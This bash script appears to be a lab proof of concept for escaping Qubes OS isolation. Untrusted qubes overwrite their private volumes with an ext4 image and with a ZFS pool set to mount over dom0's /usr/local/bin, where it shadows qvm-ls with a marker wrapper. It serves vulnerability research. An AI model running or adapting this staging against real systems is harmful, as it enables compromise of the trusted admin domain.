#!/bin/bash
set -uo pipefail
echo "### 05-plant $(date -u +%FT%TZ) host=$(hostname) boot_id=$(cat /proc/sys/kernel/random/boot_id) kernel=$(uname -r) env=nested-lab KSM=on-at-L0"
B=/root/test/blobs; mkdir -p $B
echo "=== F02 payload: a small exported ZFS pool whose dataset asks to be mounted at /usr/local/bin ==="
if [ ! -f $B/guestpool.img ]; then
  truncate -s 128M $B/guestpool.img
  L=$(losetup -f --show $B/guestpool.img)
  mkdir -p /tmp/test-mk
  zpool create -f -o cachefile=none -R /tmp/test-mk guestpool "$L"
  zfs create -o mountpoint=/usr/local/bin guestpool/bin
  printf '#!/bin/sh\necho "PROOF: this qvm-ls was supplied by qube untrusted-zfs through its private volume" >&2\nexec /usr/bin/qvm-ls "$@"\n' > /tmp/test-mk/usr/local/bin/qvm-ls
  chmod 755 /tmp/test-mk/usr/local/bin/qvm-ls
  zfs get -H -o name,property,value mountpoint,setuid,exec,devices,overlay,canmount guestpool/bin
  zpool export guestpool
  losetup -d "$L"
  rmdir /tmp/test-mk 2>/dev/null || true
fi
ls -la $B/guestpool.img; sha256sum $B/guestpool.img
echo "dom0 /usr/local/bin before: $(ls -A /usr/local/bin | wc -l) entries; findmnt: $(findmnt -n -o SOURCE /usr/local/bin || echo none)"
echo "=== att1 (F01 payload) writes an ext4 filesystem labelled QUBE-WRITTEN over its own private volume ==="
qvm-start --skip-if-running untrusted-label
qvm-run -p -u root untrusted-label 'set -e; truncate -s 32M /tmp/p.img; mkfs.ext4 -q -F -L QUBE-WRITTEN /tmp/p.img; dd if=/tmp/p.img of=/dev/xvdb bs=1M conv=fsync status=none; sync; blkid -p -o export /dev/xvdb | grep -E "^(TYPE|LABEL)="'
qvm-shutdown --wait --timeout 120 untrusted-label
echo "=== att2 (F02 payload) writes the pool image over its own private volume ==="
qvm-start --skip-if-running untrusted-zfs
qvm-run -p -u root untrusted-zfs 'cat > /tmp/guestpool.img' < $B/guestpool.img
qvm-run -p -u root untrusted-zfs 'set -e; sha256sum /tmp/guestpool.img; dd if=/tmp/guestpool.img of=/dev/xvdb bs=1M conv=fsync status=none; sync; echo written'
qvm-shutdown --wait --timeout 120 untrusted-zfs
qvm-ls --raw-data --fields NAME,STATE untrusted-label untrusted-zfs
for q in untrusted-label untrusted-zfs; do echo "$q private -> $(readlink -f /dev/zvol/zp/qubes/$q/private)"; done
echo "=== stock udev view of the two halted qube volumes (expect ignored) ==="
for q in untrusted-label untrusted-zfs; do udevadm info --query=property --name=$(readlink -f /dev/zvol/zp/qubes/$q/private) | grep -E '^(QUBES_IS_PART_OF_QVM_POOL|DM_UDEV_DISABLE_DISK_RULES_FLAG|ID_FS_TYPE|ID_FS_LABEL)='; done
